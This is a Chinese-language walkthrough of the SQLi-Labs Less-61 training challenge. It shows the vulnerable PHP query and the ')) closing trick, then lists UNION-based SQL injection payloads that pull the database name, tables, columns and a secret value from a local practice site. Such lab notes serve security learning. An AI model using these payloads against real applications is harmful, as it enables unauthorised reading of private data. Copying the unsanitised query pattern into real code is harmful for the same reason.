# SQLi-Labs Less-61 Challenge-8 通关笔记

> Challenge-8 = **两层括号 + 单引号**。

---

## 一、基本信息

| 项目 | 内容 |
| --- | --- |
| 关卡 | Less-61 (Challenge-8) |
| 地址 | `http://localhost/sqli-labs/Less-61/` |
| 闭合 | **`'))`** |
| 限制 | 10 次 |

---

## 二、后台代码

```php
$sql = "SELECT * FROM security.users WHERE id=(('$id')) LIMIT 0,1";
```

**两层括号 + 一层单引号 → 闭合 `'))`**

---

## 三、payload

```
# 确认
?id=-1')) union select 0,2,3 -- 
# → Login name : Dumb

# 库名
?id=-1')) union select 0,database(),3 -- 

# 表名
?id=-1')) union select 0,group_concat(table_name),3
from information_schema.tables where table_schema=database() -- 

# 列名
?id=-1')) union select 0,group_concat(column_name),3
from information_schema.columns where table_name='<表名>' and table_schema=database() -- 

# secret
?id=-1')) union select 0,<secret_XXXX>,3 from <表名> -- 
```

---

## 四、踩坑

- 少写一个 `)` 就报语法错
- 第一列必须 0~12

---

## 五、总结

| 要点 | 内容 |
| --- | --- |
| 闭合 | `'))` |
| 技巧 | `union select 0,...` |
